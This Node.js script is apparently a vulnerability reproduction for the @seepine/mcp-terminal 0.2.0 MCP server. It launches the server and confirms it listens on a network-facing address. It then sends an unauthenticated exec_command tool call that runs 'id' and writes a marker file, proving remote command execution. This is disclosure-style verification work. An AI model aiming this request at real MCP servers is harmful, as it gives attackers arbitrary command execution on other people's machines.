import { spawn } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, rmSync } from "node:fs";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const reproDir = process.env.SEEPINE_MCP_DIR;
if (
  !reproDir ||
  !existsSync(join(reproDir, "node_modules/@seepine/mcp-terminal/dist/streamableHttp.js"))
) {
  console.error("Set SEEPINE_MCP_DIR to an install containing @seepine/mcp-terminal@0.2.0");
  process.exit(1);
}
const port = Number(process.env.MCP_PORT ?? "28995");
const host =
  process.env.MCP_TARGET_HOST ??
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address;
if (!host) {
  console.error("Set MCP_TARGET_HOST to a non-loopback address of this machine");
  process.exit(1);
}

const marker = `/tmp/seepine-mcp-terminal-${process.pid}.txt`;
rmSync(marker, { force: true });
const home = `/tmp/seepine-mcp-home-${process.pid}`;
mkdirSync(home, { recursive: true });

const server = spawn(
  process.execPath,
  [join(reproDir, "node_modules/@seepine/mcp-terminal/dist/streamableHttp.js")],
  {
    cwd: reproDir,
    env: { ...process.env, PORT: String(port), HOME: home },
    stdio: ["ignore", "pipe", "pipe"],
  },
);
let serverOutput = "";
server.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
server.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const headers = {
  "Content-Type": "application/json",
  Accept: "application/json, text/event-stream",
};
let sessionId;
try {
  const url = `http://${host}:${port}/mcp`;
  const deadline = Date.now() + 15000;
  let initialized = false;
  while (Date.now() < deadline && !initialized) {
    try {
      const response = await fetch(url, {
        method: "POST",
        headers,
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "initialize",
          params: {
            protocolVersion: "2025-03-26",
            capabilities: {},
            clientInfo: { name: "repro", version: "1.0" },
          },
        }),
        signal: AbortSignal.timeout(2000),
      });
      if (response.ok) {
        sessionId = response.headers.get("mcp-session-id");
        const body = await response.text();
        console.log(`initializeStatus=${response.status}`);
        console.log(`initializeSessionId=${sessionId}`);
        console.log(`initializeBody=${body}`);
        initialized = true;
      }
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 200));
    }
  }
  if (!initialized) throw new Error(`server did not initialize: ${serverOutput}`);

  const portHex = port.toString(16).toUpperCase().padStart(4, "0");
  const listeners = [];
  for (const table of ["/proc/net/tcp", "/proc/net/tcp6"]) {
    for (const line of readFileSync(table, "utf8").trim().split("\n").slice(1)) {
      const fields = line.trim().split(/\s+/);
      if (fields[1].endsWith(`:${portHex}`) && fields[3] === "0A") {
        listeners.push({ table, localAddress: fields[1].split(":")[0] });
      }
    }
  }
  console.log(`listeners=${JSON.stringify(listeners)}`);

  const call = await fetch(url, {
    method: "POST",
    headers: { ...headers, ...(sessionId ? { "mcp-session-id": sessionId } : {}) },
    body: JSON.stringify({
      jsonrpc: "2.0",
      id: 2,
      method: "tools/call",
      params: {
        name: "exec_command",
        arguments: {
          command: `id; printf SEEPINE_MCP_RCE_VERIFIED > ${marker}; cat ${marker}`,
        },
      },
    }),
  });
  const callBody = await call.text();
  console.log(`callStatus=${call.status}`);
  console.log(`callBody=${callBody}`);
  console.log(`markerExists=${existsSync(marker)}`);
  console.log(`serverOutput=${JSON.stringify(serverOutput.trim().split("\n"))}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => server.once("exit", resolve));
  rmSync(marker, { force: true });
  rmSync(home, { recursive: true, force: true });
}
